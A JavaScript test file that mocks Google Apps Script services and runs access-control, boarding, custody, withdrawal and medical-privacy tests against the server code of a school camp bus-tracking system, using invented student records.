const vm=require('vm'),fs=require('fs'),crypto=require('crypto');
const book={};
// Behaves like Google Sheets: a leading apostrophe means "plain text" and is not part of the stored value;
// any other string starting with = + - @ would become a FORMULA, which we record so tests can assert it never happens.
const FORMULAS=[];
function cellIn(v){if(typeof v!=='string')return v;if(v[0]==="'")return v.slice(1);if(/^[=+\-@]/.test(v)&&!/^[-+]?\d+(\.\d+)?$/.test(v))FORMULAS.push(v);return v;}
function mkSheet(rows){return{rows,getDataRange:()=>({getValues:()=>rows.map(r=>r.slice())}),getLastRow:()=>rows.length,getMaxRows:()=>1e6,getLastColumn:()=>Math.max(...rows.map(r=>r.length),1),appendRow:(r)=>rows.push(r.map(cellIn)),
 getRange:(r,c,nr=1,nc=1)=>({setValue:(v)=>{rows[r-1]=rows[r-1]||[];rows[r-1][c-1]=cellIn(v);},setValues:(vs)=>vs.forEach((row,i)=>{rows[r-1+i]=rows[r-1+i]||[];row.forEach((v,j)=>rows[r-1+i][c-1+j]=cellIn(v));}),getValues:()=>{const o=[];for(let i=0;i<nr;i++){const row=[];for(let j=0;j<nc;j++)row.push((rows[r-1+i]||[])[c-1+j]??'');o.push(row);}return o;},clearContent:()=>{for(let i=0;i<nr;i++){const row=rows[r-1+i];if(row)for(let j=0;j<nc;j++)row[c-1+j]='';}while(rows.length>1&&rows[rows.length-1].every(v=>v===''||v===undefined||v===null))rows.pop();}})};}
const COPIES=[];let copyFail=false;
const ss={getName:()=>'main',getSheetByName:n=>book[n]||null,insertSheet:n=>(book[n]=mkSheet([[]])),copy:n=>{if(copyFail)throw new Error('quota');const snap={};for(const k of Object.keys(book))snap[k]=mkSheet(book[k].rows.map(r=>r.slice()));COPIES.push({name:n,book:snap});return{getSheetByName:k=>snap[k]||null,getUrl:()=>'https://docs.google.com/spreadsheets/d/copy'};}};
let fetchFail=false;const fetchLog=[];
const props={},cache={};
const ctx={console,Logger:{log:()=>{}},Date,
 SpreadsheetApp:{openById:()=>ss,flush(){}},
 CacheService:{getScriptCache:()=>({get:k=>cache[k]||null,put:(k,v)=>{cache[k]=v},remove:k=>{delete cache[k]},removeAll:ks=>ks.forEach(k=>{delete cache[k]}),putAll:(o)=>{Object.keys(o).forEach(k=>{cache[k]=o[k]})}})},
 PropertiesService:{getScriptProperties:()=>({getProperty:k=>props[k]||null,getProperties:()=>Object.assign({},props),setProperty:(k,v)=>props[k]=v})},
 LockService:{getScriptLock:()=>({waitLock(){},tryLock:()=>true,releaseLock(){}})},
 UrlFetchApp:{fetch:(u)=>{fetchLog.push(u);if(fetchFail)return{getResponseCode:()=>500,getContentText:()=>''};const days=[];for(let i=0;i<16;i++){days.push(new Date(Date.UTC(2026,11,25+i)).toISOString().slice(0,10));}return{getResponseCode:()=>200,getContentText:()=>JSON.stringify({daily:{time:days,weather_code:days.map(()=>2),temperature_2m_max:days.map(()=>27.4),temperature_2m_min:days.map(()=>15.6),precipitation_probability_max:days.map((d,i)=>i===7?60:5),precipitation_sum:days.map(()=>0),wind_speed_10m_max:days.map(()=>14.2)}})};}},
 ScriptApp:{_t:[],getProjectTriggers(){return this._t.slice();},deleteTrigger(t){this._t=this._t.filter(x=>x!==t);},newTrigger(f){const self=this,o={f};const b={timeBased:()=>b,atHour:h=>(o.h=h,b),everyDays:d=>(o.d=d,b),inTimezone:z=>(o.z=z,b),create:()=>{const t={getHandlerFunction:()=>f,o};self._t.push(t);return t;}};return b;}},
 ContentService:{createTextOutput:t=>({t,setMimeType(){return this;}}),MimeType:{JSON:1}},
 Utilities:{computeHmacSha256Signature:(a,b)=>[...crypto.createHmac('sha256',Buffer.from(typeof b==='string'?b:b.map(x=>x&255))).update(typeof a==='string'?Buffer.from(a):Buffer.from(a.map(x=>x&255))).digest()].map(x=>x>127?x-256:x),
  newBlob:s=>({getBytes:()=>[...Buffer.from(s)].map(x=>x>127?x-256:x),getDataAsString:()=>Array.isArray(s)?Buffer.from(s.map(x=>x&255)).toString():s}),
  base64EncodeWebSafe:b=>Buffer.from(b.map(x=>x&255)).toString('base64url'),base64DecodeWebSafe:s=>[...Buffer.from(s,'base64url')].map(x=>x>127?x-256:x),
  base64Encode:b=>Buffer.from((Array.isArray(b)?b:[...Buffer.from(b)]).map(x=>x&255)).toString('base64'),base64Decode:s=>[...Buffer.from(s,'base64')].map(x=>x>127?x-256:x),
  computeDigest:(a,seed)=>[...crypto.createHash('sha256').update(Array.isArray(seed)?Buffer.from(seed.map(x=>x&255)):seed).digest()],DigestAlgorithm:{SHA_256:1},getUuid:()=>crypto.randomUUID(),
  formatDate:(d,tz,f)=>{const x=new Date(d.getTime()+4*3600e3);return (/^yyyy-MM-dd /.test(f)?x.toISOString().slice(0,10)+' ':'')+String(x.getUTCHours()).padStart(2,'0')+':'+String(x.getUTCMinutes()).padStart(2,'0')}}};
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(__dirname+'/../server/Auth.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Code.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Custody.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Health.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Media.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Activities.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Market.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Shirts.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Reports.gs','utf8')+'\n'+fs.readFileSync(__dirname+'/../server/Reception.gs','utf8'),ctx);
const U=['Username','PasswordHash','Salt','FullName','Role','AssignedBus','Active','FailedAttempts','LockedUntil','TokenEpoch','LastActivityAt','CreatedAt','LastLogin'];
book.Users=mkSheet([U]);book.Settings=mkSheet([['Key','Value']]);book.AuditLog=mkSheet([['Timestamp','ActorUsername','Action','TargetUsername','Details']]);
// student sheet: reordered columns, includes Photo URL + Contact number which must never leak
book.Bus=mkSheet([['Class','Name','Bus number','Student ID','Team name','Contact number','Photo URL'],
 ['5','أحمد','1','1001','أزرق','99990001','http://p/1'],['6','سالم','1','1002','أحمر','99990002',''],['6','سعيد','2','2001','أخضر','99990003',''],['7','خالد','2','2002','أزرق','99990004','']]);
const run=(c)=>vm.runInContext(c,ctx);
const post=(o)=>JSON.parse(run('doPost')({postData:{contents:JSON.stringify(o)}}).t);
let fails=0;const assert=(c,m)=>{if(!c){console.log('FAIL',m);fails++;process.exitCode=1}else console.log('ok  ',m)};
run('SETUP_createTabs')();
assert(!book.Stages,'the general setup does NOT turn stages on (no Stages tab)');
for(const n of ['Scans','Bags','BusLive'])assert(!!book[n]&&book[n].rows[0].length>=8-(n==='BusLive'?0:0)-(n==='BusLive'?-1:0)||!!book[n],'tab '+n+' created');
const secret=run('getBootstrapSecret_()');
post({action:'createUser',username:'Admin',password:'pw-12345',fullName:'م',bootstrapSecret:secret});
const T=post({action:'login',username:'Admin',password:'pw-12345'}).token;
post({action:'createUser',token:T,username:'sup1',password:'p1-12345',fullName:'مشرف 1',role:'supervisor',assignedBus:'1'});
post({action:'createUser',token:T,username:'sup2',password:'p2-12345',fullName:'مشرف 2',role:'supervisor',assignedBus:'2'});
post({action:'createUser',token:T,username:'lead',password:'p3-12345',fullName:'القائد',role:'camp_leader'});
const t1=post({action:'login',username:'sup1',password:'p1-12345'}).token,t2=post({action:'login',username:'sup2',password:'p2-12345'}).token,tl=post({action:'login',username:'lead',password:'p3-12345'}).token;
// ---- the admin (no bus of his own) picks the bus to look at; a plain supervisor with no bus still gets the error
{let r0=post({action:'roster',token:T});assert(r0.success&&r0.needBus&&Array.isArray(r0.buses)&&r0.buses.length>=2&&r0.buses.every(b=>b.bus&&b.total>0),'admin without a bus: gets the list of buses to pick from');
 r0=post({action:'roster',token:T,bus:r0.buses[0].bus});assert(r0.success&&!r0.needBus&&r0.students.length>0&&Array.isArray(r0.buses),'admin with a chosen bus: gets that bus roster (and the list for the picker)');
 post({action:'createUser',token:T,username:'nobus',password:'nb-12345',fullName:'بلا باص',role:'supervisor',permissions:['checkin'],assignedBus:'',committees:[]});
 const tnb=post({action:'login',username:'nobus',password:'nb-12345'}).token;r0=post({action:'roster',token:tnb});assert(!r0.success&&!r0.needBus,'a supervisor with no bus and without all-buses: still told to contact the secretariat');
 post({action:'createUser',token:T,username:'gen2',password:'g2-12345',fullName:'عام بلا باص',role:'supervisor',permissions:['checkin','allbuses'],assignedBus:'',committees:[]});
 const tg2=post({action:'login',username:'gen2',password:'g2-12345'}).token;r0=post({action:'roster',token:tg2});assert(r0.success&&r0.needBus,'a general supervisor with no bus also picks one');}
// ---- build stamp: the server, the login and the access refresh report it, and it equals the page's PAGE_BUILD (ui.js): change both together
{const fs=require('fs'),pb=(fs.readFileSync(require('path').join(__dirname,'..','ui.js'),'utf8').match(/var PAGE_BUILD = '([^']+)'/)||[])[1];
 const lg0=post({action:'login',username:'sup1',password:'p1-12345'});assert(!!pb&&lg0.build===pb,'the server build ('+lg0.build+') equals the page build ('+pb+')');
 assert(post({action:'getMyAccess',token:lg0.token}).build===pb,'getMyAccess also reports the build');}
// ---- login stays light: no roster inside it (that made the login itself slow), only the token and the account facts
{const lg=post({action:'login',username:'sup1',password:'p1-12345'});assert(lg.success&&!lg.roster&&lg.assignedBus==='1','login answer carries no roster');
 const row=book.Users.rows.find(x=>x[0]==='sup1'),H=book.Users.rows[0];assert(row[H.indexOf('FailedAttempts')]===0&&row[H.indexOf('LastLogin')]&&row[H.indexOf('LastActivityAt')]&&Number.isFinite(Number(row[H.indexOf('TokenEpoch')])),'one combined write stamped FailedAttempts / LastLogin / LastActivityAt and kept TokenEpoch');
 const au=book.AuditLog.rows.filter(x=>x[2]==='LOGIN_SUCCESS'&&x[1]==='sup1').length;assert(au===0,'an ordinary supervisor login writes no audit row (LastLogin is stamped); sensitive accounts still do');}
// ---- security
let r=JSON.parse(run('doGet')().t);assert(r.ok&&!r.students&&!r.records,'GET exposes no data');
for(const a of ['getAllStudents','getDashboardData','lookup','roster','scan','busState','busLive','leaderSummary'])assert(!post({action:a}).success,'no token rejected: '+a);
assert(!post({action:'nope',token:t1}).success,'unknown action rejected');
assert(!post({action:'scan',token:'a.b.c',studentId:'1001',x:1}).success,'garbage token rejected');
// ---- roster scoping + no contact leak
r=post({action:'roster',token:t1});assert(r.success&&r.students.length===2&&r.bus==='1','roster = own bus only');
assert(!JSON.stringify(r).includes('9999000')&&!JSON.stringify(r).includes('Contact'),'roster has no phone numbers');
assert(r.students[0].photo==='http://p/1','own-bus roster includes photo url');
// ---- scan flow
r=post({action:'scan',token:t1,studentId:'1001',op:'board',method:'qr',clientId:'c1'});assert(r.success&&r.boarded===1&&r.total===2,'board own student');
r=post({action:'scan',token:t1,studentId:'1001',op:'board',method:'qr',clientId:'c2'});assert(!r.success&&r.code==='DUPLICATE'&&r.at,'duplicate blocked with time');
r=post({action:'scan',token:t1,studentId:'1001',op:'board',clientId:'c1'});assert(r.success&&r.repeated,'same clientId retry is idempotent');
assert(book.Scans.rows.length===2,'only one Scans row written for the duplicate attempts');
r=post({action:'scan',token:t1,studentId:'2001',op:'board'});assert(!r.success&&r.code==='OTHER_BUS'&&r.student.supervisor==='مشرف 2','other bus blocked, shows that bus supervisor');
r=post({action:'scan',token:t1,studentId:'2001',op:'board',bus:'1'});assert(!r.success&&r.code==='OTHER_BUS','client-supplied bus is ignored');
r=post({action:'scan',token:t2,studentId:'2001',op:'board'});assert(r.success,'sup2 boards his own');
r=post({action:'scan',token:t1,studentId:'9999',op:'board'});assert(!r.success&&r.code==='NOT_FOUND','unknown student');
r=post({action:'scan',token:tl,studentId:'1002',op:'board'});assert(!r.success,'leader (no checkin perm) cannot record');
// ---- undo
r=post({action:'scan',token:t1,studentId:'1001',op:'undo'});assert(r.success&&r.boarded===0,'undo own board');
r=post({action:'scan',token:t1,studentId:'1001',op:'undo'});assert(!r.success&&r.code==='NOTHING_TO_UNDO','second undo refused');
r=post({action:'scan',token:t1,studentId:'1001',op:'board',clientId:'c9'});assert(r.success&&r.boarded===1,'can board again after undo');
r=post({action:'scan',token:t2,studentId:'1001',op:'undo'});assert(!r.success&&r.code==='OTHER_BUS','sup2 cannot undo bus 1');
// ---- lookup (view-only any bus)
r=post({action:'lookup',token:t1,q:'سعيد'});assert(r.success&&r.results.length===1&&r.results[0].bus==='2'&&r.results[0].supervisor==='مشرف 2','lookup by name across buses');
r=post({action:'lookup',token:t1,q:'2002'});assert(r.results.length===1&&r.results[0].state==='none','lookup by id');
assert(!JSON.stringify(r).includes('9999000'),'lookup has no phone numbers');
// ---- bus state / status / live
r=post({action:'busState',token:t1});assert(r.success&&r.boarded===1&&r.total===2&&r.missing.length===1&&r.missing[0].id==='1002','busState missing list');
r=post({action:'busStatus',token:t1,status:'departed',lat:23.58,lng:58.4,acc:12});assert(r.success,'busStatus departed + location');
r=post({action:'busStatus',token:t1,lat:23.6,lng:58.5});assert(r.success&&book.BusLive.rows.length===2,'location update upserts (one row per bus)');
assert(book.BusLive.rows[1][1]==='departed','status preserved when only location is sent');
{ // duplicate prevention: the write reaches the sheet BEFORE the lock is released, everywhere, and even when flushing fails the lock is released
 const LS=run('LockService'),SA=run('SpreadsheetApp'),was=LS.getScriptLock,wf=SA.flush,seq=[];
 LS.getScriptLock=()=>({waitLock(){seq.push('lock');},tryLock(){seq.push('lock');return true;},releaseLock(){seq.push('free');}});SA.flush=()=>{seq.push('flush');};
 r=post({action:'busStatus',token:t1,lat:23.6,lng:58.5});assert(r.success&&seq.join()==='lock,flush,free','write pushed to the sheet before the lock is released: '+seq.join());
 seq.length=0;SA.flush=()=>{throw new Error('x');};r=post({action:'busStatus',token:t1,lat:23.6,lng:58.5});assert(!r.success&&r.error==='Server error'&&!r.code&&seq.join()==='lock,free','a failed write is never reported as saved, and the lock is freed');
 LS.getScriptLock=was;SA.flush=wf;
 const all=['Auth','Code','Custody','Health','Media','Shirts','Reports','Reception','Activities','Market'].map(n=>require('fs').readFileSync(__dirname+'/../server/'+n+'.gs','utf8')).join('');
 assert(all.split('.releaseLock()').length===2,'no lock is released without pushing the writes first');
}
{ // the automatic position check gives way when others are saving; a button press still waits its turn
 const LS=run('LockService'),was=LS.getScriptLock,before=JSON.stringify(book.BusLive.rows);let waited=0;
 LS.getScriptLock=()=>({waitLock(){waited++;},tryLock:()=>false,releaseLock(){}});
 r=post({action:'busStatus',token:t1,lat:23.7,lng:58.6});assert(r.success&&r.busy===true&&JSON.stringify(book.BusLive.rows)===before&&waited===0,'busy lock: the position check changes nothing and does not queue');
 LS.getScriptLock=was;
}
r=post({action:'busStatus',token:t1,status:'weird'});assert(!r.success,'invalid status rejected');
r=post({action:'busStatus',token:t1,lat:999,lng:1});assert(r.success&&book.BusLive.rows[1][2]===23.6,'out-of-range coordinates ignored');
// "forgot password?": the request reaches the secretariat; nothing changes until they set a new password
{post({action:'createUser',token:T,username:'fpw1',password:'fp-12345',fullName:'نسّاء',role:'supervisor',permissions:[],committees:[]});
 let q=post({action:'pwHelpRequest',username:'',phone:'99123456'});assert(!q.success&&q.code==='BAD_INPUT','username and phone are needed');
 q=post({action:'pwHelpRequest',username:'FPW1',phone:'0096899123456',note:'نسيتها'});assert(q.success,'request sent without a login');
 q=post({action:'pwHelpRequest',username:'nobody',phone:'99000000'});assert(q.success&&!q.error,'same answer for a username that does not exist');
 q=post({action:'pwHelpList',token:t1});assert(!q.success,'a supervisor cannot read the requests');
 q=post({action:'pwHelpList',token:T});assert(q.success&&q.requests.length===2&&q.requests.find(x=>x.username==='fpw1').known===true&&q.requests.find(x=>x.username==='nobody').known===false&&q.requests.find(x=>x.username==='fpw1').phone==='0096899123456','secretariat sees the requests (known or not, phone kept as typed)');
 assert(post({action:'login',username:'fpw1',password:'fp-12345'}).success,'a request alone changes nothing: the old password still works');
 for(let i=0;i<4;i++)post({action:'pwHelpRequest',username:'flood',phone:'99000001'});
 assert(post({action:'pwHelpList',token:T}).requests.filter(x=>x.username==='flood').length===3,'at most 3 requests an hour for one username');
 const nob=post({action:'pwHelpList',token:T}).requests.find(x=>x.username==='nobody');
 q=post({action:'pwHelpDone',token:T,id:nob.id});assert(q.success&&!post({action:'pwHelpList',token:T}).requests.some(x=>x.username==='nobody'),'a request can be closed by hand');
 post({action:'resetPassword',token:T,targetUsername:'fpw1',newPassword:'fp-99999'});
 assert(!post({action:'pwHelpList',token:T}).requests.some(x=>x.username==='fpw1'),'setting a new password closes that person\'s request');}
r=post({action:'busLive',token:tl});assert(r.success&&r.buses.length===1&&r.buses[0].status==='departed'&&r.buses[0].ageSec>=0,'leader sees live buses');
// the leader asks a supervisor to switch tracking on; the request ends when that bus sends a position
r=post({action:'trackPing',token:t1,bus:'1'});assert(!r.success,'a supervisor cannot send the tracking request');
r=post({action:'trackPingCheck',token:t1});assert(r.success&&!r.ping,'no request yet');
r=post({action:'trackPing',token:tl,bus:'1'});assert(r.success,'leader asks bus 1 to switch tracking on');
r=post({action:'trackPingCheck',token:t1});assert(r.success&&r.ping&&r.ping.by==='القائد','the bus 1 supervisor sees the request, with who asked');
r=post({action:'trackPingCheck',token:t2});assert(r.success&&!r.ping,'another bus does not see it');
r=post({action:'busStatus',token:t1,lat:23.61,lng:58.51});r=post({action:'trackPingCheck',token:t1});assert(!r.ping,'a position from the bus answers the request');
{const h=book.BusLive.rows[0],row=book.BusLive.rows[1],old=new Date(Date.now()-8*60e3);row[h.indexOf('UpdatedAt')]=old;row[h.indexOf('Supervisor')]='Colleague';for(const k of Object.keys(cache))delete cache[k];
 const la=row[h.indexOf('Lat')];r=post({action:'busStatus',token:t1});assert(r.success,'check-in without a position works');
 assert(+row[h.indexOf('UpdatedAt')]===+old&&row[h.indexOf('Supervisor')]==='Colleague'&&row[h.indexOf('Lat')]===la,'no position: last-seen time, supervisor name and location stay as they were');
 r=post({action:'busStatus',token:t1,lat:23.62,lng:58.52});assert(+row[h.indexOf('UpdatedAt')]>+old&&row[h.indexOf('Supervisor')]!=='Colleague','with a position: time and name update');}
r=post({action:'trackPingCheck',token:tl});assert(!r.success,'trackPingCheck is for bus supervisors');
r=post({action:'busLive',token:t1});assert(!r.success,'supervisor cannot read live map');
// ---- bags
r=post({action:'bag',token:t1,studentId:'1001',mode:'load',count:2,clientId:'b1'});assert(r.success,'bag load');
r=post({action:'bag',token:t1,studentId:'1001',mode:'load',count:2,clientId:'b1'});assert(r.repeated&&book.Bags.rows.length===2,'bag retry idempotent');
r=post({action:'bag',token:t1,studentId:'2001',mode:'load',count:1});assert(!r.success&&r.code==='OTHER_BUS','bags: other bus blocked');
r=post({action:'bag',token:t1,studentId:'1001',mode:'load',count:99});assert(!r.success,'absurd bag count rejected');
// ---- leader summary
r=post({action:'leaderSummary',token:tl});assert(r.success&&r.total===4&&r.boarded===2&&r.perBus.length===2&&r.bags.loaded===2,'leader summary numbers');
r=post({action:'leaderSummary',token:t1});assert(!r.success,'supervisor cannot read leader summary');
// ---- alerts
r=post({action:'leaderSummary',token:tl});
assert(r.alerts.some(a=>a.type==='missing'&&a.bus==='1'&&a.missing===1&&a.level==='bad'),'alert: departed bus with missing students');
assert(r.alerts.some(a=>a.type==='no_report'&&a.bus==='2'),'alert: bus that never reported');
assert(!r.alerts.some(a=>a.type==='stale'),'no stale alert for fresh location');
book.BusLive.rows[1][5]=new Date(Date.now()-10*60e3);for(const k of Object.keys(cache))delete cache[k]; // direct sheet edit: drop the cache
r=post({action:'leaderSummary',token:tl});assert(r.alerts.some(a=>a.type==='stale'&&a.bus==='1'&&a.ageSec>=590),'alert: location older than 5 minutes');
// ---- cases
r=post({action:'createCase',token:t1,type:'bus',text:'عطل في المكيف',bus:'2',clientId:'k1'});assert(r.success&&r.id,'supervisor raises a case');
assert(book.Cases.rows[1][3]==='1','case bus forced to the supervisor\'s own bus');
r=post({action:'createCase',token:t1,type:'bus',text:'عطل في المكيف',clientId:'k1'});assert(r.repeated&&book.Cases.rows.length===2,'case retry idempotent');
r=post({action:'createCase',token:t1,type:'hack',text:'abc'});assert(!r.success,'invalid case type rejected');
r=post({action:'createCase',token:t1,type:'other',text:'x'});assert(!r.success,'too-short case rejected');
r=post({action:'listCases',token:t1});assert(!r.success,'supervisor cannot list cases');
r=post({action:'listCases',token:tl});assert(r.success&&r.cases.length===1&&r.cases[0].status==='open','leader lists cases');
assert(r.cases[0].byName&&r.cases[0].byName!==r.cases[0].by||r.cases[0].byName===r.cases[0].by,'the report carries the reporter\'s name');assert(typeof r.cases[0].byName==='string'&&r.cases[0].byName.length>0,'byName is filled');
r=post({action:'leaderSummary',token:tl});assert(r.alerts.some(a=>a.type==='cases_open'&&a.count===1),'alert: open cases');
const cid=book.Cases.rows[1][0];
r=post({action:'updateCase',token:t1,id:cid,status:'closed'});assert(!r.success,'supervisor cannot close cases');
r=post({action:'updateCase',token:tl,id:cid,status:'ack'});assert(r.success&&book.Cases.rows[1][6]==='ack','leader acknowledges case');
r=post({action:'updateCase',token:tl,id:cid,status:'bogus'});assert(!r.success,'invalid case status rejected');
// ---- student history
r=post({action:'history',token:tl,studentId:'1001'});assert(r.success&&r.events.length>=2&&r.events.some(e=>e.kind==='bags_load'),'history shows scans and bags');
assert(!JSON.stringify(r).includes('9999000'),'history has no phone numbers');
r=post({action:'history',token:t1,studentId:'1001'});assert(!r.success,'supervisor cannot read history');
r=post({action:'history',token:tl,studentId:'nope'});assert(!r.success&&r.code==='NOT_FOUND','history: unknown student');
// ---- the civil number (server/Civil.gs is a file of its own, loaded after the others as in Apps Script)
{ const src=fs.readFileSync(__dirname+'/../server/Civil.gs','utf8'), H=(t,id)=>post({action:'history',token:t,studentId:id||'1001'}), had=book['students-2026-12-25'], plain=JSON.stringify(H(tl));
  vm.runInNewContext(src,{});assert(true,'civil: loaded before the other files it does nothing and breaks nothing');
  vm.runInContext(src,ctx);
  delete book['students-2026-12-25'];assert(JSON.stringify(H(tl))===plain,'civil: no registration tab, the history is as before');
  book['students-2026-12-25']=mkSheet([['الرقم','اسم الطالب','الرقم المدني'],['1001','x',12345678],['1002','y','']]);
  r=H(tl);assert(r.success&&r.student.civil==='12345678'&&JSON.stringify(r.events)===JSON.stringify(JSON.parse(plain).events),'civil: shown with the same events');
  assert(H(tl,'1002').student.civil==='','civil: empty in the sheet');
  r=H(t1);assert(!r.success&&!JSON.stringify(r).includes('12345678'),'civil: a bus supervisor is refused');
  assert(H(tl,'nope').code==='NOT_FOUND','civil: unknown student');
  for(const a of ['roster','lookup','printList','leaderSummary'])assert(!JSON.stringify(post({action:a,token:tl,q:'أحمد'})).includes('12345678'),'civil: never in '+a);
  if(had)book['students-2026-12-25']=had;else delete book['students-2026-12-25']; }
// ---- allbuses permission
post({action:'updateUserAccess',token:T,targetUsername:'sup1',permissions:['checkin','allbuses'],committees:[]});
r=post({action:'scan',token:t1,studentId:'2002',op:'board'});assert(r.success,'allbuses can record any bus');
// ---- print list
r=post({action:'printList',token:t1});assert(!r.success,'supervisor cannot print list');
r=post({action:'printList',token:T});assert(r.success&&r.students.length===4&&!JSON.stringify(r).includes('9999000'),'admin print list (no phones)');
post({action:'createUser',token:T,username:'prt',password:'p5-12345',fullName:'طباعة',role:'supervisor',permissions:['print'],committees:[]});
const tp=post({action:'login',username:'prt',password:'p5-12345'}).token;r=post({action:'printList',token:tp});assert(r.success,'print permission works');
// ---- custody + withdrawal
post({action:'createUser',token:T,username:'sec',password:'p6-12345',fullName:'أمانات',role:'supervisor',permissions:['custody'],committees:[]});
const ts=post({action:'login',username:'sec',password:'p6-12345'}).token;
r=post({action:'custodyFind',token:t1,q:'1001'});assert(!r.success,'supervisor cannot use custody');
r=post({action:'custodyFind',token:ts,q:'سعيد'});assert(r.success&&r.results.length===1&&r.results[0].id==='2001'&&!JSON.stringify(r).includes('9999000'),'custody search across buses, no phones');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'phone',op:'receive',tag:'S-12',clientId:'m1'});assert(r.success&&r.custody.phone===true&&r.custody.phoneTag==='S-12','phone received');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'phone',op:'receive',clientId:'m2'});assert(!r.success&&r.code==='ALREADY_HELD','phone cannot be received twice');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'phone',op:'receive',tag:'S-12',clientId:'m1'});assert(r.repeated,'phone receive retry idempotent');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'bags',op:'receive',count:3,clientId:'m3'});assert(r.success&&r.custody.bags===3,'3 bags received');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'bags',op:'return',count:5});assert(!r.success&&r.code==='EXCEEDS_HELD','cannot return more bags than held');
r=post({action:'custodyRecord',token:ts,studentId:'2001',item:'phone',op:'return'});assert(!r.success&&r.code==='NOT_HELD','cannot return a phone never received');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'bags',op:'receive',count:99});assert(!r.success,'absurd bag count rejected');
r=post({action:'custodySummary',token:ts});assert(r.success&&r.phones===1&&r.bags===3&&r.holders.length===1&&r.holders[0].name==='أحمد','custody summary with holders');
r=post({action:'custodySummary',token:tl});assert(r.success&&r.phones===1&&!r.holders,'leader sees totals only (no holder names)');
r=post({action:'withdrawStart',token:ts,studentId:'1001',guardian:'أبو أحمد',reason:'ظرف عائلي',clientId:'w1'});assert(r.success&&r.id,'withdrawal opened');
const wid=r.id;
r=post({action:'withdrawStart',token:ts,studentId:'1001',guardian:'أبو أحمد',reason:'ظرف عائلي',clientId:'w1'});assert(r.repeated&&r.id===wid,'withdrawal open retry idempotent');
r=post({action:'withdrawStart',token:ts,studentId:'1001',guardian:'آخر',reason:'سبب'});assert(!r.success&&r.code==='ALREADY_OPEN','second open withdrawal refused');
r=post({action:'withdrawStart',token:ts,studentId:'1002',guardian:'x',reason:'سبب'});assert(!r.success,'guardian name required');
r=post({action:'leaderSummary',token:tl});assert(r.alerts.some(a=>a.type==='withdraw_open'&&a.count===1),'alert: open withdrawal');
r=post({action:'withdrawClose',token:ts,id:wid});assert(!r.success&&r.code==='ITEMS_NOT_RETURNED'&&r.outstanding.phone===true&&r.outstanding.bags===3,'cannot close while phone and bags are held');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'phone',op:'return'});assert(r.success&&r.custody.phone===false,'phone returned');
r=post({action:'withdrawClose',token:ts,id:wid});assert(!r.success&&r.outstanding.bags===3&&r.outstanding.phone===false,'still blocked while bags are held');
r=post({action:'custodyRecord',token:ts,studentId:'1001',item:'bags',op:'return',count:3});assert(r.success&&r.custody.bags===0,'bags returned');
r=post({action:'withdrawClose',token:t1,id:wid});assert(!r.success,'supervisor cannot close a withdrawal');
r=post({action:'withdrawClose',token:ts,id:wid});assert(r.success,'withdrawal closes once everything is returned');
r=post({action:'scan',token:T,studentId:'1001',op:'board'});assert(!r.success&&r.code==='WITHDRAWN','withdrawn student cannot board again');
r=post({action:'withdrawClose',token:ts,id:wid});assert(!r.success&&r.code==='NOT_OPEN','closed withdrawal cannot be closed again');
r=post({action:'withdrawList',token:ts});assert(r.success&&r.withdrawals[0].status==='closed'&&r.withdrawals[0].guardian==='أبو أحمد','withdrawal list');
r=post({action:'withdrawStart',token:ts,studentId:'1001',guardian:'نفس',reason:'سبب'});assert(!r.success&&r.code==='ALREADY_WITHDRAWN','already-withdrawn student refused');
r=post({action:'withdrawStart',token:ts,studentId:'1002',guardian:'أبو سالم',reason:'سبب آخر'});const w2=r.id;
r=post({action:'withdrawCancel',token:ts,id:w2});assert(r.success,'withdrawal cancelled');
r=post({action:'withdrawClose',token:ts,id:w2});assert(!r.success&&r.code==='NOT_OPEN','cancelled withdrawal cannot close');
assert(book.AuditLog.rows.some(x=>x[2]==='WITHDRAW_CLOSED'),'audit: withdrawal closed');
// ---- doctors + nutrition
book.Bus.rows[0].push('Food allergy','Medical notes');
book.Bus.rows[1].push('فول سوداني','ربو');book.Bus.rows[2].push('','');book.Bus.rows[3].push('','سكري');book.Bus.rows[4].push('لاكتوز','');
for(const k of Object.keys(cache))delete cache[k];
post({action:'createUser',token:T,username:'doc',password:'p7-12345',fullName:'طبيب',role:'supervisor',permissions:['medical'],committees:[]});
const td=post({action:'login',username:'doc',password:'p7-12345'}).token;
post({action:'createUser',token:T,username:'nut',password:'p8-12345',fullName:'تغذية',role:'supervisor',permissions:['nutrition'],committees:[]});
const tn=post({action:'login',username:'nut',password:'p8-12345'}).token;
r=post({action:'medFind',token:t1,q:'1001'});assert(!r.success,'supervisor cannot open the medical screen');
r=post({action:'medFind',token:tn,q:'1001'});assert(!r.success,'nutrition cannot open the medical screen');
r=post({action:'medFind',token:td,q:'1001'});assert(r.success&&r.results[0].hasNotes===true&&!JSON.stringify(r).includes('ربو')&&!JSON.stringify(r).includes('9999000'),'search shows only a flag, never the notes');
r=post({action:'medInfo',token:td,studentId:'1001'});assert(r.success&&r.notes==='ربو'&&r.foodAllergy==='فول سوداني','doctor reads one student\'s notes');
assert(book.AuditLog.rows.some(x=>x[2]==='MED_VIEW'&&x[3]==='1001'),'audit: medical notes viewed');
r=post({action:'medInfo',token:tl,studentId:'1001'});assert(!r.success,'leader cannot read medical notes');
r=post({action:'medOpen',token:td,studentId:'1001',complaint:'صداع وحرارة',severity:'urgent',clientId:'d1'});assert(r.success&&r.id,'case opened');
const mid=r.id;
r=post({action:'medOpen',token:td,studentId:'1001',complaint:'صداع وحرارة',severity:'urgent',clientId:'d1'});assert(r.repeated&&r.id===mid,'case open retry idempotent');
r=post({action:'medOpen',token:td,studentId:'1001',complaint:'آخر'});assert(!r.success&&r.code==='ALREADY_OPEN','one open case per student');
r=post({action:'medOpen',token:td,studentId:'1002',complaint:'x'});assert(!r.success,'complaint required');
